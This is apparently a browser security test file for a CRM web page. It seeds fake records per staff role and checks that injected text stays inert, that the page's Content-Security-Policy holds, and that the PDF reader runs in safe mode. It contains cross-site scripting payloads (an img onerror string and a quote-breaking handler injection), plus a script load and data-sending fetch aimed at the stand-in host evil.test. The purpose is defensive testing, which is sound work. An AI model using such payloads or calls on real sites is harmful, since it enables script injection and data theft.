// test_SEC28.mjs — in a real browser, made-up people and lists only, nothing leaves this computer:
//  1. words typed by an outsider (a request, a message, a file name) are shown as words on the CRM page and run nothing;
//  2. the page policy in _headers does not stop anything the CRM uses, for every role, and stops an outside script and an outside send;
//  3. the plan reader always opens files in its safe mode.
// SEC_ROOT=<folder> tests another copy of the page (before / after). Run: TZ=America/Chicago node tools/tests/test_SEC28.mjs [role,role]
import fs from 'fs'; import path from 'path'; import { fileURLToPath } from 'url'; import { createRequire } from 'module';
const require = createRequire(import.meta.url); const { chromium } = require('playwright');
const HERE = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..'), ROOT = process.env.SEC_ROOT || HERE, NOPOL = !!process.env.NOPOL;
const POL = (/\n\/index\.html\n  Content-Security-Policy: (.*)/.exec(fs.readFileSync(path.join(HERE, '_headers'), 'utf8')) || [])[1] || '';
let bad = 0; const ok = (c, m, x) => { if (!c) bad++; console.log((c ? '  ok   ' : '  FAIL ') + m + (c || x === undefined ? '' : '  ' + JSON.stringify(x).slice(0, 700))); };
const sleep = ms => new Promise(r => setTimeout(r, ms)), HIT = '<img src=x onerror="window.__ran=(window.__ran||0)+1">', QT = "Q'-(window.__ran=9)-'", PHONE = !!process.env.PHONE;   /* QT: closes the text of a button and starts a command */
const ROLES = { admin: 'Admin', office: 'Office', pm: 'Project Manager', apm: 'Assistant PM', super: 'Superintendent', field: 'Field', marketing: 'Marketing Manager', estimator: 'Estimator' };
const users = Object.keys(ROLES).map((r, i) => ({ id: 'u' + (i + 1), name: 'Sample ' + r, email: r + '@t.test', role: ROLES[r], active: true, payType: 'salary' }));
const now = new Date().toISOString();
const seed = () => new Map(Object.entries({ users, customers: [{ id: 'C1', name: 'Pat ' + HIT, phone: '', address: '1 Sample Rd' }],
  leads: [{ id: 'L1', name: 'Porch ' + HIT, client: 'Pat ' + HIT, address: '1 Sample Rd ' + HIT, source: 'Website', stage: 'New Lead', notes: HIT, message: HIT, websiteLead: true, createdAt: now, assignedTo: 'Sample pm', pm: 'Sample pm' }],
  projects: [{ id: 'P1', name: 'Bath ' + HIT, client: 'Pat ' + HIT, address: '1 Sample Rd', pm: 'Sample pm', super: 'Sample super', status: 'active', type: 'Residential' }],
  projectDocs: [{ id: 'D1', pid: 'P1', name: 'plan ' + HIT + '.pdf', type: 'Plans', at: now, by: 'Pat ' + HIT }], estimates: [{ id: 'E1', pid: 'P1', name: 'Est ' + QT, client: 'Pat ' + QT, description: HIT, status: 'draft', total: 10, createdAt: now, lines: [{ desc: 'Paint ' + HIT, description: HIT, qty: 1, unit: 'ea', price: 10 }] }],
  invs: [{ id: 'I1', pid: 'P1', num: '1001', amt: 10, status: 'sent', date: now.slice(0, 10), description: HIT, trade: HIT, client: 'Pat ' + QT, source: HIT }], expenses: [{ id: 'X1', pid: 'P1', amt: 5, vendor: 'Shop ' + QT, desc: HIT, description: HIT, date: now.slice(0, 10), source: HIT }], schedule: [{ id: 'SC1', pid: 'P1', title: 'Visit ' + QT, description: HIT, date: now.slice(0, 10) }], dailyLogs: [], gc_lead_inbox: [{ id: 'IN1', name: 'Pat ' + HIT, client: 'Pat ' + QT, description: HIT, transcript: HIT, source: 'Website ' + HIT, message: 'data:' + HIT, at: now, createdAt: now }],
  subs: [{ id: 'S1', name: 'Sample Sub ' + HIT, trade: 'Paint' }, { id: 'S2', name: 'Sub ' + QT, company: 'Sub ' + QT, contact: HIT, description: HIT, trade: 'Paint' }] }).map(([k, v]) => [k, { key: k, value: v, updated_at: now }]));
const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url'), jwt = m => b64({ alg: 'HS256', typ: 'JWT' }) + '.' + b64({ sub: 'id-' + m, email: m, role: 'authenticated', exp: Math.floor(Date.now() / 1e3) + 36000 }) + '.x';
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.png': 'image/png', '.webp': 'image/webp', '.svg': 'image/svg+xml', '.txt': 'text/plain', '.wasm': 'application/wasm' };
export async function open(b, who, policy){
  const KV = seed(), refused = [], errs = [], outside = []; const mail = who + '@t.test';
  const c = await b.newContext({ viewport: PHONE ? { width: 390, height: 844 } : { width: 1366, height: 850 }, isMobile: PHONE, hasTouch: PHONE, serviceWorkers: 'block' });
  c.on('console', m => { const t = m.text(); if (/Content Security Policy|Refused to/i.test(t)) refused.push(t.slice(0, 240)); }); 
  const J = (r, o, s) => r.fulfill({ status: s || 200, headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*', 'access-control-expose-headers': '*' }, body: JSON.stringify(o) });
  await c.route('**/*', async r => {
    const q = r.request(), u = new URL(q.url()), m = q.method();
    if (m === 'OPTIONS') return J(r, {});
    if (/supabase\.co$/.test(u.hostname)) {
      const usr = { id: 'id-' + mail, email: mail, aud: 'authenticated', role: 'authenticated', user_metadata: {}, app_metadata: {} };
      if (/\/auth\/v1\/token/.test(u.pathname)) return J(r, { access_token: jwt(mail), refresh_token: 'r', token_type: 'bearer', expires_in: 36000, expires_at: Math.floor(Date.now() / 1e3) + 36000, user: usr });
      if (/\/auth\/v1\/user/.test(u.pathname)) return J(r, usr);
      const t = (/\/rest\/v1\/([^/]+)/.exec(u.pathname) || [])[1];
      if (t === 'gc_staff') { const e = (u.searchParams.get('email') || '').replace(/^i?l?i?k?e?q?\.|^eq\./, '').toLowerCase(); let l = Object.keys(ROLES).map(x => ({ email: x + '@t.test', name: 'Sample ' + x, role: x === 'admin' ? 'admin' : 'staff', profile: x, active: true, payroll: x === 'admin' })); if (e) l = l.filter(x => x.email === e); return J(r, /object/.test(q.headers().accept || '') ? l[0] : l); }
      if (t === 'gc_kv' || t === 'app_data') {
        if (m === 'POST' || m === 'PATCH') { try { [].concat(q.postDataJSON()).forEach(x => x && x.key && KV.set(x.key, Object.assign({ updated_at: new Date().toISOString() }, x))); } catch (e) {} return J(r, [], 201); }
        const k = u.searchParams.get('key') || ''; let l = [...KV.values()];
        if (/^eq\./.test(k)) l = l.filter(x => x.key === k.slice(3)); else if (/^in\./.test(k)) { const s = k.slice(4, -1).split(',').map(x => x.replace(/^"|"$/g, '')); l = l.filter(x => s.includes(x.key)); } else if (/^like\./.test(k)) { const z = k.slice(5).replace(/[*%].*$/, ''); l = l.filter(x => x.key.startsWith(z)); }
        return J(r, l); }
      return J(r, []); }
    if (u.hostname === 'crm.grayco-cs.com') {
      if (/^\/\.netlify\/functions\//.test(u.pathname)) return J(r, { ok: true, items: [], rows: [], list: [] });
      const rel = decodeURIComponent(u.pathname === '/' ? '/index.html' : u.pathname); let f = path.join(ROOT, rel); if (!fs.existsSync(f)) f = path.join(HERE, rel);
      if (!f.startsWith(ROOT) && !f.startsWith(HERE) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) return r.fulfill({ status: 404, body: '' });
      const h = { 'content-type': MIME[path.extname(f)] || 'application/octet-stream' }; if (rel === '/index.html' && policy) h['content-security-policy'] = policy;
      return r.fulfill({ status: 200, headers: h, body: fs.readFileSync(f) }); }
    outside.push(u.hostname); if (/evil/.test(u.hostname)) return r.fulfill({ status: 200, headers: { 'access-control-allow-origin': '*' }, contentType: 'text/javascript', body: 'window.__evil=1' });
    return r.fulfill({ status: 200, contentType: /\.css|fonts\.googleapis/.test(u.href) ? 'text/css' : 'text/javascript', body: '' });
  });
  await c.addInitScript(() => { try { ['_helpShown', 'gc_help_welcomed', 'gc_tour_done'].forEach(k => localStorage.setItem(k, '1')); } catch (e) {} });
  const p = await c.newPage(); p.on('pageerror', e => errs.push(String(e.message).slice(0, 160))); p.on('dialog', d => d.dismiss().catch(() => {}));
  await p.goto('https://crm.grayco-cs.com/index.html', { waitUntil: 'domcontentloaded', timeout: 60000 });
  await p.waitForSelector('#gc-auth-email', { timeout: 60000 }); await sleep(1200);
  await p.fill('#gc-auth-email', mail); await p.fill('#gc-auth-password', 'Made-up-1'); await p.click('#gc-auth-submit');
  await p.waitForFunction(() => !document.getElementById('gc-auth-email') && (window.innerWidth < 500 || [...document.querySelectorAll('aside nav button')].filter(x => x.offsetParent).length > 0), null, { timeout: 60000 }).catch(() => {});
  await sleep(4000); return { c, p, KV, refused, errs, outside };
}
const b = await chromium.launch({ args: ['--no-sandbox', '--disable-dev-shm-usage'] });
try {
  for (const who of (process.argv[2] || Object.keys(ROLES).join(',')).split(',')) {
    const w = await open(b, who, NOPOL ? '' : POL), { p } = w;
    const st = await p.evaluate(() => ({ gate: !!document.getElementById('gc-auth-email'), nav: [...document.querySelectorAll(window.innerWidth < 500 ? 'button' : 'aside nav button')].filter(x => x.offsetParent).length }));
    ok(!st.gate && st.nav > 0, who + ': signs in, the menu is there', st);
    const seen = await p.evaluate(async () => { let n = 0; const txt = [...document.querySelectorAll('aside nav button')].filter(x => x.offsetParent).map(x => x.textContent.trim()).filter(t => !/sign out|log out/i.test(t)).slice(0, 40);
      for (const t of txt) { const x = [...document.querySelectorAll('aside nav button')].find(y => y.offsetParent && y.textContent.trim() === t); if (!x) continue; try { x.click(); n++; } catch (e) {} await new Promise(r => setTimeout(r, 450));
        /* every button on this screen that carries outsider text in its command is pressed */
        [...document.querySelectorAll('[onclick*="__ran"],[onchange*="__ran"],[onmouseover*="__ran"],[oninput*="__ran"]')].slice(0, 25).forEach(z => { window.__carry = (window.__carry || 0) + 1; ['onclick', 'onchange', 'onmouseover', 'oninput'].forEach(k => { const at = z.getAttribute(k); if (at && /__ran/.test(at)) { try { new Function('event', at).call(z, {}); } catch (e) {} } }); }); } return n; }).catch(e => 'stopped ' + e.message.slice(0, 80));
    const ran = await p.evaluate(() => window.__ran || 0); console.log('  note   ' + who + ': buttons carrying outsider text pressed: ' + await p.evaluate(() => window.__carry || 0));
    ok(ran === 0, who + ': ' + seen + ' tabs opened, no outsider words ran', { ran });
    console.log('  note   ' + who + ' sees ' + (await p.evaluate(() => [...document.querySelectorAll('aside nav button')].filter(x => x.offsetParent).map(x => x.textContent.trim().slice(0, 14)).join(' | '))).slice(0, 330));
    const ref = [...new Set(w.refused)]; ok(!ref.length, who + ': the policy stopped nothing the CRM uses', ref);
    if (who === 'admin') {
      const r = await p.evaluate(async h => { const o = {}; try { o.li = window.gcLeadInfo && gcLeadInfo.liText ? 1 : 0; } catch (e) {}
        window.pdfjsLib = { getDocument: a => { o.pdf = a; return { promise: Promise.resolve({}) }; }, GlobalWorkerOptions: {} }; try { window.pdfjsLib.getDocument({ data: new Uint8Array(2) }); window.pdfjsLib.getDocument && (o.pdf1 = o.pdf); } catch (e) { o.e = e.message; }
        const x = await (await fetch('https://ieeonhpfahmwwecizdut.supabase.co/rest/v1/gc_kv?key=eq.leads')).json(); o.lead = x[0] && JSON.stringify(x[0].value).slice(0, 400);
        const live = new MessageEvent('message', { data: JSON.stringify({ event: 'postgres_changes', payload: { data: { record: { key: 'leads', value: [{ name: 'Porch ' + h }] } } } }) }); o.live = live.data;
        await new Promise(res => { const s = document.createElement('script'); s.src = 'https://evil.test/x.js'; s.onload = s.onerror = res; document.head.appendChild(s); }); o.evil = !!window.__evil;
        o.sent = await fetch('https://evil.test/take?x=1').then(() => true, () => false); return o; }, HIT);
      ok(r.pdf1 && r.pdf1.isEvalSupported === false, 'the plan reader opens every file in its safe mode', r.pdf1 && Object.keys(r.pdf1));
      ok(r.lead && !/onerror=|<img/.test(r.lead), 'a request read from the database carries no code into the page', r.lead);
      ok(/Porch/.test(r.live) && !/onerror=/.test(r.live), 'a change that comes in while the page is open carries no code either', r.live);
      ok(!r.evil, 'a script from an unknown address is not loaded'); ok(!w.outside.includes('evil.test'), 'data can not be sent to an unknown address');
    }
    const er = [...new Set(w.errs)]; if (er.length) console.log('  note   page errors ' + who + ': ' + JSON.stringify(er).slice(0, 400));
    await w.c.close();
  }
} finally { await b.close(); }
console.log(bad ? 'FAILED ' + bad : 'ALL PASS'); process.exit(bad ? 1 : 0);
